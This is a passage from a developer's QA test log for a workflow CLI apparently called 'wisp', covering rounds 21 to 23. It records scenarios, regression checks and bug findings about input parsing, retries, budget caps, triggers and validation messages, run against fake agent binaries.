| R19 #1, R19 #3, R17 #5, R10 #5 (`tasks.a.outputs`), R7 slips, R16 #1 | hold: `fo_bad` `.item` refused; `nest` `kind: move` → `files[1].kind as one of add, edit, delete`; `effort: ultra` refused; `sl.yml` every GitHub-style read refused with what reads; `--help`/`my flow` names refused |

Still open and seen again (not re-reported): R20 #4 (a stopped run says `done 3` of 3), R7 #5 (`--retry a --change '{"a":{…}}'`
→ `a has started: only a step that hasn't can change`) together with R8 #4/R19 #6 (after fixing `fx`'s prompt and `apply`,
`edit <run> --retry a` reran the old `FXA1` and `FXB1`, without saying so), R18 #4/#5 (trigger `cut` → `rel` needing `version`:
`trigger fire cut --payload '{"version":"3.0.0"}'` → `failed: rel needs version=…`, a trigger can't give inputs), R10 #5 (`run rel
--help` is the generic help; `rel needs version=…` doesn't show the input's `description`), R9 #8 / R10 #4 (`workflows status
last` → `no workflow run last`; `rerun last` right after a workflow reran its newest *step* `m[os=linux]` as a stand-alone `MRM
linux` task), R12 #4 (`show <step>` → `(output: update wisp to see this)`), R8 #8 (two runs of `rel` tell the lead identical
headers), R9 #9 (the `DuplicateKeyPolicy` leak), R18 #6's second half (`ids=3` for `items: { type: integer }` → `["3"]`).

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | Newcomer's YAML slips, 23 files (`needs: a`, unknown/cyclic/self needs, `depends_on`, `if` on an unknown step, reading a step it doesn't need, `retries: -1`, no prompt, `output: string`, `timeout: 10m`/`0`, `concurrency: "2"`, duplicate key, `agent: cluade`, `mode: readonly`, `budget: 20`/`{dollars: 20}`, `worktree: yes`, `on: {trigger: nope}`, `steps:` for `tasks:`, empty workflow) | PASS: each named with its path and fix (type errors still print twice, R7 #11; `timeout: 10m` still doesn't say minutes) |
| 2 | Release manager: `rel` with a described required `version`, boolean `dry`, list `targets`, enum `env`, phases Build/Ship, `foreach` over an input, `if` on inputs (`inputs.env == 'prod'`, `!inputs.dry`, `inputs.dry == false`) | PASS: `rel needs version=…`; defaults skip `prod`/`real`/`notdry`; `dry=false env=prod targets=npm` runs all with one `pub`; `status` shows `phases Build, Ship` and the inputs |
| 3 | Fix a failed step by talking to its agent: `str` fails (`"maybe"` for `enum: [yes, no]`), `reply <a's task> "answer yes or no only"` (the agent now answers `"yes"`), `wait <run>` | **FAIL**: the step's task now holds `{"type":"output","value":"yes"}`, the run stays `failed`, `b` skipped, `reply` says only `✓ sent` (finding 1) |
| 4 | Fix the YAML and retry: `fx` fails, fix `a`'s prompt, `plan` (shows the change), `apply`, `edit <run> --retry a`; `--change` + `--retry` | open (R7 #5, R19 #6): the retry runs the old prompt; a new `run fx` takes the fix |
| 5 | Spend cap: `bud` (`budget: { usd: 0.015 }`, three $0.01 steps) → `c` cut; `edit <run> --retry c` alone; then with `--budget '{"usd":1}'` | **FAIL**: `--retry c` alone → `Done: retrying c`, exit 0, and the run fails again at once (`the run's budget ($0.015) is spent`) (finding 2). With `--budget` PASS |
| 6 | Concurrency: `cc` (`concurrency: 1`, 3-way gated matrix), `edit --concurrency 3` mid-run | PASS: one running, then all three |
| 7 | Inputs typed every way on the CLI: `ids=@ids.json`, `cfg=@cfg.json`, `msg=@msg.txt`, `n=03`/`+3`/`1e1`/`10.0`, `r=.5`/`1/2`/`1,5`, `dry=TRUE`/`1`/`y`/`False`, `cfg=region=eu`, empty values | PASS: files read as JSON or text, bad numbers/booleans refused with the type (`dry=TRUE` → `is a boolean`, no "true or false"), empty `n=` refused, empty list/text fill `[]`/`""` |
| 8 | Same inputs over `wisp mcp` `workflows_run` with an inline spec, as an agent writes them: `ids: "[3,4]"`, `ids: "3,4"`, `cfg: "{\"region\":\"eu\"}"`, `cfg: "@file"`, `n: "5"`, `dry: "TRUE"` | **FAIL**: `ids: "[3,4]"` runs with `ids=["[3","4]"]`; `cfg` as JSON text refused `is a object`; the CLI reads both as JSON (finding 3) |
| 9 | Lead agent over `/api/mcp` (gated task): `workflows_run rel` twice with inputs (`targets: "npm, brew"`, `version: 4`), `dry: "no"`, `env: "Prod"`, `project:` | PASS: runs start, slips refused with why, `project` refused for an agent; both end messages reach the next turn |
| 10 | Gating logic: `optional: true` lint + `if: tasks.lint.state == 'failed'` fix step; `&&`, `||`, `!=`, `<` on numbers, `!( … )`, `== '2'` vs a number, a list as the condition, `if:` without `${{ }}`, two `${{ }}` joined by `&&` | PASS (the optional failure ends `done`, exit 0; the fix step sees `state=failed`). Nit: `"${{ a }} && ${{ b }}"` → `'}' isn't part of an expression`, not "write one `${{ … }}` around it" |
| 11 | Matrix retry by id: `mr` (2-way matrix, both fail), `edit --retry 'm[os=linux]'`, `'m[k=x]'`, `'m[1]'` | PASS: the one id retried; bad ids refused listing `m[os=linux], m[os=mac], after` |
| 12 | One-workflow formula, run like a script: `run --formula g/str.yml`, `run --formula g/rel.yml version=2.0 --wait` | **FAIL**: generic usage, exit 2, ending `a task that starts with run: wisp --formula ../g/str.yml -- run …`; `version=2.0` is taken as a workflow's name (finding 4) |
| 13 | Hand edits beside wisp.yml: `workflows set fx '{…}'`, `workflows remove sub` (both declared in `.wisp/`), then `plan` | **GAP**: both say `ok`, no word that `.wisp/` declares them; `plan` then shows `drift` (good) (finding 5) |
| 14 | Long prompts in files: `prompt: "@prompts/review.md"`, `"@./prompts/review.md"`, `{ file: … }`, `${file("prompts/review.md")}` | `${file(…)}` PASS (`PFILE review the diff…`; a missing file refused at validate, without the formula or step). **GAP**: `@prompts/review.md` passes validate and the agent gets the literal text `@prompts/review.md` (finding 6) |
| 15 | Factory review with no verdict: `rej` (`review` never says APPROVE), `"add a readme line" --factory rej --wait`; `--factory bld --wait --json` | PASS: `✗ review · The review gave no verdict after 1 round`, exit 1; `bld` exit 0 |
| 16 | Stop one step's task mid-run: `long`, `stop <a's task>` | PASS: `✗ a it ended stopped: claude exited with SIGTERM`, `b`/`c` skipped, run `failed`, exit 1 |
| 17 | Run from elsewhere: `run fx` from `repo/svc`, from another git repo `/tmp/wf21/other`, with `--project /tmp/wf21/other`, `--project svc`, `project=…` | PASS: repo root from `svc`; `--project` path used; `svc` → `no project named svc`; `project=` → `fx has no input project` |

### Status (fix/wf-r22)

| Finding | Status |
|---|---|
| 1 a reply to a failed step's task doesn't change the run | fixed in the guidance: the run task's refusal points at `--retry` and says a reply doesn't change the run |
| 2 `--retry` on a budget-cut step says it worked | fixed: refused while the budget is spent, with how to raise it (a `--budget` in the same edit is set first) |
| 3 MCP JSON text for list/object inputs | fixed: read as JSON for declared lists and objects |
| 4 `run --formula F` with no name / only `k=v` | fixed: the formula's only workflow runs; verified |
| 6 `prompt: "@file"` sent literally; object inputs can't declare `properties` | fixed: validate points at `${file(…)}`; `properties` is read |
| 5 | open (`workflows set/remove` on a `.wisp/`-declared workflow) |

### Findings (round 21)

1. **bug, medium**: replying to a failed step's task gives the step the answer it needed, but the run never sees it.
   - `x run str --formula ../g/str.yml --wait` with the agent answering `"maybe"` → `✗ a its output needs it as one of yes,
     no (it gave "maybe")`, `– b`, exit 1. `x reply <a's task> "answer yes or no only"` → `✓ sent`; the agent's second turn
     answers `{"type":"output","value":"yes"}` (`show <task> --json` presentation). `wait <run>` → still `✗ a … "maybe"`,
     `failed`, exit 1; `workflows status --json` keeps `out: null`.
   - wisp itself sends users there: replying to the run's task says `reply to one of its steps' tasks, or change the run`
     (`plugins/workflows/host/src/lib.rs:410`).
   - Expected: a new turn on a failed step's task of an ended (or running) run re-checks its output and, if it passes,
     marks the step done and starts what it skipped (as `--retry` does, without a fresh agent); or the reply says
     `str's run already failed at a: wisp workflows edit <run> --retry a`. Code: the step-turn handling in
     `plugins/workflows/host/src/run.rs` (only turns of a running run's steps are read), the follow-up interceptor above.
2. **bug, low–medium**: `workflows edit <run> --retry c` on a step the budget cut says `Done: retrying c`, exit 0, and the
   run fails again at once.
   - `bud` (`budget: { usd: 0.015 }`, three $0.01 steps) → `– c the run's budget ($0.015) is spent`, exit 1. `x workflows
     edit <run> --retry c` → `said Done: retrying c`, exit 0; `wait` → the same `– c … is spent`, `failed`.
   - Expected: edit is "all or nothing: a refusal says why": refuse with `the run has cost $0.02 of its $0.015 budget:
     add --budget '{"usd":…}' (or null) to retry c`. Code: retry in `plugins/workflows/core/src/edit.rs` (no check of
     `spec.budget` against the run's cost).
3. **bug, medium**: over MCP, an input given as JSON text isn't read as JSON, though the CLI reads it: a list is split on
   its commas, an object is refused.
   - `workflows_run` (inline spec, `ids: { type: array, items: { type: integer } }`, `cfg: { type: object }`):
     `"ids": "[3,4]"` → started, the agent got `ids=["[3","4]"]`; `"cfg": "{\"region\":\"eu\"}"` → `input cfg is a object,
     not "{…}"`. On the CLI `ids='[3,4]'` → `[3,4]`, `cfg='{"region":"eu"}'` and `cfg=@cfg.json` → the object.
     Agents often send JSON text for structured arguments. (Extends R6 #4b, which refused it; now the list is silently
     wrong. R18 #6 asked the same for objects "inline, @file, MCP"; the MCP part is still missing.)
   - Expected: a declared `array`/`object` given as a text that parses as JSON of that type is that JSON, on every path;
     only other text splits on commas. Code: `Run::new`'s conversion (`plugins/workflows/core/src/lib.rs`, around the
     array/boolean/number branch R18 named) — the CLI's JSON parse lives in `crates/wisp/src/tasks_cli.rs` (`input_value`).
4. **UX gap, low–medium**: `wisp run --formula F` with no name, or with only `k=v` words, doesn't run F's one workflow.
   - `x run --formula ../g/str.yml` (F declares only `str`) → the generic `run` usage, exit 2, ending `a task that starts
     with run: wisp --formula ../g/str.yml -- run …` (a hint for a prompt that starts with "run", irrelevant here).
     `x run --formula ../g/rel.yml version=2.0 --wait` → `declares no task or workflow named version=2.0: it declares rel`.
   - Expected: when F declares exactly one task or workflow, run it with the `k=v` words as its inputs; otherwise
     `../g/rel.yml declares rel and fx: name one (wisp run rel --formula ../g/rel.yml version=2.0)`. A `k=v` word is never
     taken as a name. Code: `crates/wisp/src/tasks_cli.rs:448` and the usage fallback before it.
5. **UX gap, low**: `wisp workflows set` / `workflows remove` on a workflow declared in `.wisp/` change it with no warning.
   - `x workflows set fx '{"a":{…"prompt":"FXSET"}}'` → prints the new `fx`, exit 0; `x workflows remove sub` → `ok true`.
     Nothing says `fx is declared in .wisp/wisp.yml: the next apply puts it back`. `plan` then shows `~ workflow/fx (drift:
     changed in wisp since the last apply)` and `+ workflow/sub (new)`, so the next `apply` silently undoes the hand edit.
   - Expected: say it (`fx is declared in /tmp/wf21/repo/.wisp/wisp.yml; edit it there, or this lasts until the next
     apply`), or refuse without `--force`. Code: `workflows.set`/`workflows.remove` in `plugins/workflows/host/src/lib.rs`
     (the resources plugin knows the applied provenance).
6. **UX gap, low**: a step prompt written as `@path` (the CLI's way to give a file) is sent to the agent literally, and an
   object input can't declare its fields.
   - `.wisp/pf.wisp.yml` `a: { prompt: "@prompts/review.md" }` → validate ✓, apply ✓, the agent's prompt is
     `@prompts/review.md`. `${file("prompts/review.md")}` works (and a missing file is refused), but nothing points there.
   - `js.yml` `cfg: { type: object, required: true, properties: { region: { type: string } } }` → `properties isn't
     something wisp reads`, so an object input can't say its shape, though step outputs check `properties`/`required`.
   - Expected: validate refuses a prompt that is only `@<path>` with `write ${file("prompts/review.md")} to use the file`;
     input declarations read `properties`/`required` as output schemas do (the same checker). Code: the step `check` in
     `plugins/workflows/core/src/lib.rs`; the input-declaration words list there (R20 #2's fix).

## Round 22 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at c7ccb37d, copied to `/tmp/wf22/bin/wisp`, port 4958, `HOME=/tmp/wf22/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf22/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf22/gate`. Repo `/tmp/wf22/repo` (round 21's `.wisp/`, git-initialised),
formulas in `/tmp/wf22/g*/`, an empty git repo `/tmp/wf22/fresh`. User MCP `/tmp/wf22/mcp.py`; lead agent MCP
`/tmp/wf22/hmcp.py` with a gated task's headers. `x` = the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R21 #1 reply to a failed step's task | holds as fixed (guidance): `reply <run task>` → `to redo a step, wisp workflows edit <run> --retry <step> (a reply to a step's task doesn't change the run)`, exit 1; a reply to the step's task still says only `✓ sent` and the run stays failed (as documented) |
| R21 #2 `--retry` on a budget-cut step | holds: `the run has cost $0.02 of its $0.015 budget, so c wouldn't start: raise it …`, exit 1; with `--budget '{"usd":1}'` c runs, run `done` |
| R21 #3 MCP JSON text for list/object | holds: `ids: "[3,4]"`, `cfg: "{\"region\":\"eu\"}"` → agent got `ids=[3,4] region=eu` |
| R21 #4 `run --formula F` with no name / only `k=v` | holds for a one-workflow formula (`str`, `rel version=2.0`). **Incomplete** for a formula with several (finding 6) |
| R21 #6 `prompt: "@file"`; object `properties` | `@file` holds (`write prompt: "${file(…)}"`). `properties` is accepted but not checked (finding 2) |
| R20 #1–#3, #5–#7 | hold: YAML 1.2 `yes`/`no` stay text (`YNA ok=no mode=on`), `requried`/`defualt` → did-you-mean, stopped `lng` + `--retry a` runs a, b, c → `done`, `project: svc/api` refused, `inputs.ids.0` reads `1`, `edit <run> retry=a` → `--retry a` |
| R19/R18 fixes | hold: `output[0].item.path` refused, `effort: ultra` refused, `k=@missing.txt` refused before the run, `pr: number` → `write pr: { type: number }` |
| Older spot checks | hold: `run --wait --timeout 2` → exit 124 (text and `--json`, top-level `id`), `wait <stopped run>` exit 1, `workflows remove nosuch`, `ls --state error` |

Still open (not re-reported): R5 #11 (`workflows_status says where the run is` in the CLI), R7 #5 (retry runs the old
prompt), R8 #4 (unapplied `.wisp/` edits run the applied spec silently; seen again with a `${file()}` prompt), R10 #9
(`workflows run rel version=2` refused), R12 #4 (`(output: update wisp to see this)`), R16 (`rerun <run> k=v` → usage;
no did-you-mean on `run lnog`), R18 #4 (no trigger inputs), R18 #7 (stop/status by name), R18 #8 (raw serde wording,
e.g. `on: { schedule: … }`, `needs: "a"`, `matrix: { t: "${{ inputs.x }}" }`), R19 #4 (list `items` types unchecked:
`ids=[1,"a"]` runs), R20 #4 (`done` counts skipped steps), R21 #5 (`workflows set/remove` on a declared workflow).

### Scenarios

| # | Persona, goal, steps | Result |
|---|---|---|
| 1 | Newcomer's slips, 26 files: GitHub-Actions `tasks.a.outputs.v`, `steps.a.output`, `secrets.X`/`env.X`, `inputs.verison`, `agent: claud`/`gpt5`, `budget: 5`/`{tokens}`/`{usd: "1"}`, a field the schema lacks in a prompt and in `if`, unclosed `${{`, tab indent, duplicate key, `needs: [a, a]`, step `"my step"`, `matrix: { os: [] }`, `foreach` over a `type: string` input | PASS for most (each names the fix). **GAP**: `foreach` over a declared string input and an empty matrix axis pass validate (finding 4) |
| 2 | Release engineer passing values on the CLI: `who=@octocat`, `msg=a=b c`, `n=1e3`, `i=007`, `i=-5`, `flag=TRUE`, `msg=@@x`, `msg=\@x` | PASS except **FAIL**: no way to give a text starting with `@` (finding 1) |
| 3 | Platform engineer typing an object input: `cfg: { type: object, properties: { region: { type: string } } }` with `cfg={"region":5}`; `required: [region]` with `cfg={}` | **FAIL**: both run (finding 2) |
| 4 | Lead agent over `/api/mcp`: `workflows_run rel` with `version: 2.1` (number), `targets: "npm"`, `env: "Prod"`, `targets: []` | PASS: `RELBUMP 2.1`, `Prod` refused (`one of stage, prod`), `[]` → `pub` skipped |
| 5 | Change and re-apply: drop step `prod`, change `bump`'s prompt, rename `long` → `lng`; `plan`, `apply --prune`, `run long`, `rerun <old long run>` | PASS: plan shows the field diff and `--prune removes them (workflow/long)`; `run long` → `no … workflow named long` (no did-you-mean, open) |
| 6 | Flaky step guard: `a: { timeout: 1, retries: 1 }` gated forever, `b` needs `a`; `workflows status --json` mid-way, `wait`, `show <a's task>` | run PASS (`✗ a it ran past its timeout`, `– b`, exit 1, `why: try 1 failed: it ran past its timeout`). **FAIL**: the step's task says `You stopped this run` (finding 5) |
| 7 | Factory user: `"add a div function" --factory bld --wait`, `run bld --wait`, `run bld "add a div function" --wait`, `--factory bdl`, MCP `workflows_run {name: bld}` | `--factory` PASS. **GAP**: `run bld` never points at `--factory`; with a prompt it launches a plain task (finding 3) |
| 8 | Scheduling: `on: { schedule: "…" }` (GitHub style), `cron: "*/5 * * *"`, `"every 5 minutes"`, `"61 * * * *"`, no cron, `inputs:` on a trigger; `trigger fire cut version=2` | slips PASS (`Couldn't read … as a schedule`, `Bad minute field: 61`, `a schedule needs cron`). **FAIL**: `fire cut version=2` drops the words (finding 7) |
| 9 | Newcomer in a fresh repo (no `.wisp/`): `validate`, `plan`, `apply`; then from `repo/svc` (a subfolder) | subfolder PASS (finds `repo/.wisp`). **GAP**: the fresh repo gets a usage line only, exit 2 (finding 8) |
| 10 | Steering a running run from the CLI: `lng` gated, `edit --add '{"check":…}'`, `--add` as YAML, `--change c`, `--skip b`, `--skip nosuch`, `--concurrency 3` on `cc` | PASS (`check` and `LONGC-CHANGED` ran, concurrency 1→3 started the waiting two). YAML `--add` → raw `expected a map` (R4 #11 wording, open) |
| 11 | CI script reading results: `run fx --wait --json` (`steps[].out`), `run --formula bud.yml --wait` (two workflows), `run --formula bud.yml x=1` | `--json` PASS. **FAIL**: several workflows: no names listed, `k=v` taken as a name (finding 6) |
| 12 | Habits from other tools: `wisp workflows ls`, `factory ls`, `factories list`, `workflow list`, `run rel -f version=2`, `--version 2`, `--input version=2` | **GAP**: `factories list` launched an agent; `workflows ls`/`factory ls` refused while `trigger ls` works (finding 9). `--version`/`--input` refusals PASS; `-f version=2` → `No file at …/version=2` |

### Status (fix/wf-r23b)

| Finding | Status |
|---|---|
| 1 no way to pass a value starting with `@` | fixed: `@@x` is the text `@x`; a missing file's refusal says so |
| 6 `run --formula F` with several workflows | fixed: no name or only `k=v` lists them and asks for one |
| 7 `trigger fire t k=v` dropped the words | fixed: refused, pointing at `--payload` |
| 8 no `.wisp/`: validate/plan/apply printed a usage line | fixed: says there's no `.wisp/` and what to do |
| 2, 3, 4, 5, 9 | open (object input fields; factory names to `run`; foreach over a string / empty matrix at validate; a timed-out step says "you stopped"; `factories`/`workflows ls` aliases) |

### Findings (round 22)

1. **bug, low–medium**: on the CLI a text input can't start with `@`; `@@` doesn't escape it.
   - `x run v --formula ../g3/vals.yml who=@octocat` → `who=@octocat: no file octocat (its text is what the input gets)`,
     exit 2. `msg=@@x` → the agent got `msg=@@x`; `msg=\@x` → `\@x`. A GitHub handle, an npm scope (`pkg=@wisp/ui`), a
     decorator can't be passed. Over MCP `who: "@octocat"` reaches the agent as `@octocat`. Round 15 #8 / round 17 #3
     asked for `k=@@…` as the literal; `missing_input_file` skips `@@…` but `input_value` never strips one `@`.
   - Expected: `k=@@x` gives `@x` (and the missing-file refusal says so: `a text that starts with @: who=@@octocat`).
     Code: `input_value` / `missing_input_file` in `crates/wisp/src/tasks_cli.rs:776` and `:797`.
2. **bug, low–medium**: an object input's `properties` and `required: [...]` are accepted but never checked.
   - `g/js.yml` `cfg: { type: object, required: true, properties: { region: { type: string } } }`: `cfg={"region":5}` →
     `done`, the agent got `region=5`. `g2/objreq.yml` `cfg: { type: object, required: [region], properties: … }` →
     validate ✓; `cfg={}` → `done`, `OREQ ` (empty); the list `[region]` only made `cfg` itself required. Round 21 #6
     made validate read `properties` ("an object input can't say its shape"), so it now looks enforced.
   - Expected: a given object is checked against its `properties`/`required` as step outputs are (`missing_output`,
     `plugins/workflows/core/src/lib.rs:1020`): `input cfg needs region as a text`; `required: [..]` on an input means
     the fields. Code: `check_inputs` (`plugins/workflows/host/src/run.rs:819`), which checks only the top-level type.
3. **UX gap, low–medium**: `wisp run <factory>` doesn't lead to the factory; with a prompt it starts a plain task.
   - `x run bld --wait` (`bld` is a declared, applied factory) → `no declared task, recipe or workflow named bld` + usage,
     exit 2. `x run bld "add a div function" --wait` → a plain claude task `run bld add a div function`, no stations.
     MCP `workflows_run {name: bld}` → `no workflow named bld`. `--factory bdl` → `no factory named bdl: factories has
     default, bld, rej` (no did-you-mean, unlike workflows).
   - Expected: `bld is a factory: wisp "what to build" --factory bld --wait` (exit 2, nothing launched) on the CLI and
     the MCP tool; a did-you-mean on `--factory`. Code: the `run` fallback in `crates/wisp/src/tasks_cli.rs` (before
     `run_recipe`), `resolve` in `plugins/workflows/host/src/run.rs:800`.
4. **UX gap, low**: validate passes two shapes that can only fail or do nothing at run time.
   - `g3/fe.yml` `who: { type: string }`, `a: { foreach: "${{ inputs.who }}" }` → validate ✓; every run →
     `✗ a foreach: ${{ inputs.who }} gave a text, not a list`, exit 1.
   - `g3/mtx.yml` `a: { matrix: { os: [] } }` → validate ✓; the run is `done`, exit 0, `total 0`: the step is gone with
     no line and no reason (an empty `foreach` says `gave no items`).
   - Expected: validate refuses a `foreach` on an input declared as a non-list (`inputs.who is a string: declare it
     { type: array }`) and an empty matrix axis. Code: the step `check` in `plugins/workflows/core/src/lib.rs`.
5. **bug, low–medium**: a step stopped by its `timeout:` tells its task's reader "You stopped this run".
   - `g3/to.yml` `a: { timeout: 1, retries: 1 }` (never answers): the run says `✗ a it ran past its timeout`, but `show
     <a's task>` → `◐ Stopped · You stopped this run. Follow up to pick it back up.` and `ls` lists it `review`; mid-run
     `workflows status --json` has the attempt's `out.summary` = the same text. The user stopped nothing.
   - Expected: the timeout stop passes its reason (`Timed out · it ran past its 1 min timeout`), as a restart does
     (`Ending.reason`, `plugins/runtime/core/src/land.rs:29`). Code: the timeout stop in
     `plugins/workflows/host/src/run.rs` (`TIMED_OUT`, `:577`).
6. **bug, low**: `run --formula F` with several workflows (R21 #4 fixed only the one-workflow case).
   - `x run --formula ../g/bud.yml --wait` (declares `bud`, `cc`) → `wisp run --formula f.yml "what to do" (or the name
     of a task it declares)`, exit 1: no names. `x run --formula ../g/bud.yml x=1` → `declares no task or workflow named
     x=1: it declares bud, cc`: a `k=v` word taken as a name.
   - Expected: `../g/bud.yml declares bud and cc: name one (wisp run bud --formula ../g/bud.yml x=1)`, exit 2, for both.
     Code: `crates/wisp/src/tasks_cli.rs:449` (only `all[1..]` is checked for `=`, not `first`) and `:465`.
7. **bug, low–medium**: `wisp trigger fire <t> …` drops any words after the name.
   - `x trigger fire cut version=2` → `failed: rel needs version=…`, exit 1; `fire cut some random words --json` → the
     same. Nothing says the words were ignored (the open R18 #4 is that triggers can't give inputs; here the CLI also
     swallows what the user typed).
   - Expected: refuse extra words (`trigger fire takes a name (and --payload '{…}'), not version=2`), or once triggers
     take inputs, pass them. Code: `"fire"` in `crates/wisp/src/trigger_cli.rs:296`.
8. **UX gap, low–medium**: `validate`/`plan`/`apply` in a folder with no `.wisp/` print only a usage line.
   - `/tmp/wf22/fresh` (a new git repo): `x validate` → `wisp diff|validate -f F  what apply would change; schema and
     checks` + `a task that starts with validate: wisp -- validate …`, exit 2; `plan` and `apply` the same. A newcomer's
     first command doesn't say why. (`wisp workspace` here says `no .wisp/ here: wisp init makes one`.)
   - Expected: `no .wisp/ in /tmp/wf22/fresh or above: wisp init makes one (or -f wisp.yml)`, exit 1. Code: the
     `"apply" | "diff" | "validate" | "plan" | "destroy"` arm in `crates/wisp/src/main.rs:637` (falls through when
     `folder::folder` is `None`).
9. **UX gap, low–medium**: group words: `factories list` launches an agent; `ls` works for some groups only.
   - `x factories list` → `◌ launched: factories list` (a paid agent task); `x workflow list` → `did you mean wisp
     workflows list`, `x triggers ls` works. `x workflows ls` and `x factory ls` → `has no ls`, exit 2, while `wisp ls`
     and `wisp trigger ls` take it.
   - Expected: `factories` as `factory` (as `triggers` is `trigger`), or a did-you-mean like `workflow`; `ls` as `list`
     in `workflows` and `factory`. Code: the group arms in `crates/wisp/src/main.rs` (`"trigger" | "triggers"` at `:1302`)
     and `crates/wisp/src/words.rs`.

## Round 23 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 7ce679fb, copied to `/tmp/wf23/bin/wisp`, port 4957, `HOME=/tmp/wf23/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf23/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf23/gate`. Repo `/tmp/wf23/repo` (round 22's `.wisp/` plus workflow `ev` and
trigger `lab: { on: manual, workflow: ev }`), new formulas in `/tmp/wf23/s/`, round 22's in `/tmp/wf23/g*/`. User MCP
`/tmp/wf23/mcp.py`; lead agent MCP `/tmp/wf23/hmcp.py` with a gated task's headers. `x` = the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R22 #1 a text input starting with `@` | holds: `who=@@octocat` → the agent got `who=@octocat`; `msg=@nope` → `no file nope (… for the text "@nope" itself, msg=@@nope)`, exit 2 |
| R22 #6 `run --formula F` with several workflows | holds: no name and `x=1` both → `../g/bud.yml declares bud, cc: name one (wisp run <name> --formula …)`, exit 2 |
| R22 #7 `trigger fire t k=v` | holds: `takes --payload @file (the event its workflow reads as inputs.event), not "version=2"`, exit 2 (the wording leads to finding 8) |
| R22 #8 no `.wisp/` | holds: `validate`/`plan` in a fresh git repo → `no .wisp/ here (looked up to the repo's top): wisp init sets one up, or … -f <file>`, exit 2 |
| R21 #2 `--retry` on a budget-cut step | holds: refused with the `--budget` hint, exit 1; with `--budget '{"usd":1}'` it runs |
| R20 #5 relative workflow `project:` | holds (refused at validate). `project: svc` (one word) says `no project named svc: no projects are declared`, which doesn't mention a path |
| R15 #2 nested output schemas | `meta.langg` still refused; the `item has no owner` half of its expected was never done (finding 2) |

Still open and seen again (not re-reported): R3 #7 (`show <run>` has no steps), R10 #5 (`workflows list` names only, `run rel
--help` generic, no `workflows show`), R3 `workflows run lng` refused as a word, R5 #11 (`edit` prints `workflows_status says …`).

### Scenarios

| # | Persona, goal and steps | Result |
|---|---|---|
| 1 | Dev lead automating triage: `s/triage.yml` (`issue: integer`; `classify` object output with `enum` + `required`; `fix` foreach over `output.files`; `report` reads `tasks.fix.output`); `issue=12 --wait`; a bad answer (`area: db`); `issue=abc`; no issue; positional `14`; then fix the answer and `workflows edit <run> --retry classify`, `wait` | PASS: `TRFIX a.rs area=api`, `TRFIX b.rs …`; `✗ classify its output needs area as one of ui, api`; refusals clear; retry → `TRFIX c.ts area=ui`, done |
| 2 | Same inputs over the user's `wisp mcp` `workflows_run`: enum `qa`, typo `versoin`, `version: 3` + `dry: "false"` + native list, `inputs: "version=3.1"`, none | PASS (`one of stage, prod`, `has no input versoin: it takes …`, `RELBUMP2 3 dry=false`, `RELREAL` ran). Nit: a string `inputs` gets serde's `expected a map`; `rel needs version=…` is CLI syntax to an agent |
| 3 | Platform engineer gating CI on `.wisp/`: `validate --json`, `validate -f bad.yml --json`, `plan --json`, then edit a prompt and run `diff`, `plan`, `diff --exit-code` | `--json` PASS (`problems`, exit 1). **GAP**: drift exits 0, `--exit-code` refused (finding 6) |
| 4 | Factory user: `"add a div function" --factory rej --wait`, `--factory bld --wait --json` | PASS: `✗ review … no verdict`, exit 1; `--json` carries `wisp.factory` |
| 5 | Event-driven workflow: `ev` reads `${{ inputs.event.issue.number }}`; `trigger fire lab --payload @ev.json`, again with another payload, `trigger log lab`, `wait` | **FAIL**: the step ran in an empty scratch folder, not the repo (finding 1); it got `issue= title=` (the payload is at `inputs.event.payload`; finding 8). The second fire `skipped: already running` (by design, `concurrency: skip`) |
| 6 | Stop and rerun: `workflows run --name lng` (gated), `workflows stop`, `wait`, `status`, `rerun <run>`, release gates | PASS: `✗ a stopped`, `– b/c the run was stopped`, exit 1; rerun ran the workflow again, done |
| 7 | Lead agent over MCP: inline `spec` with an `integer` input given as `"88"`, codex + claude steps, `project: /tmp` on a spec, saved `rel` | PASS: `AGA pr=88`, `AGB n=3`, both in the lead's worktree; `project` refused (`an agent's workflow runs in its task's folder`) |
| 8 | YAML shapes from other tools: hyphenated input and step names (`pr-number`, `list-files`), `output.files.0`, `output.files.length`, a foreach over a whole-array output reading `item.path`/`item.pth`, a step named `lint.js`, the same workflow in two `.wisp/` files | hyphens, `.0`, `item.path`, duplicates PASS. **FAIL**: `.length` and `item.pth` pass validate and read empty (finding 2); `lint.js` can be declared but never read (finding 3) |
| 9 | Release engineer typing list/enum/boolean inputs: `targets=npm,brew`, `targets=npm targets=brew`, `targets=[]`, `env=PROD`, `dry=no`, `version=` | PASS except **FAIL**: a repeated key keeps only the last value, silently (finding 4) |
| 10 | Test-count gate: `cnt` (`failed: integer`, `fix` `if: failed > 0`) with the agent giving `"3"`, `3.0`, `0`, `2`; CLI `i=3.0`; MCP `i: 4.0` | `"3"`, `0`, `2` PASS. **FAIL**: `3.0` refused as not a whole number on all three paths (finding 5) |
| 11 | Overrides on the CLI: `run fx --project /tmp/wf23/fresh`, `--agent codex`, `--model opus`, `--worktree` | PASS: `--project` used; the rest refused with the reason |
| 12 | Newcomer: `workflows starters`, `run migrate`, `run migrate 'change=…' --wait`; editor schema `wisp schema` for a YAML language server | starters PASS. **GAP**: the editor schema doesn't describe input declarations (finding 7) |

### Status (fix/wf-r24b)

| Finding | Status |
|---|---|
| 1 a trigger-fired workflow from a repo's `.wisp/` runs in scratch | fixed: a trigger declared in a repo's formula with no `project:` gets that repo |
| 3 a step named `lint.js` | fixed: validate refuses `.`/`[` in a step's name, with a suggestion |
| 4 a repeated `k=v` keeps the last | fixed: refused, with the list form `k=a,b` |
| 5 `integer` refuses `3.0`; "a integer" | fixed |
| 8 the fire hint said `inputs.event` | fixed: `inputs.event.payload`; validate says what an event gives |
| 2, 6, 7 | open (paths into lists at validate; `plan/diff --exit-code`; `wisp schema` for inputs) |

### Findings (round 23)

1. **bug, medium**: a workflow started by a trigger declared in a repo's `.wisp/` runs in an empty scratch folder.
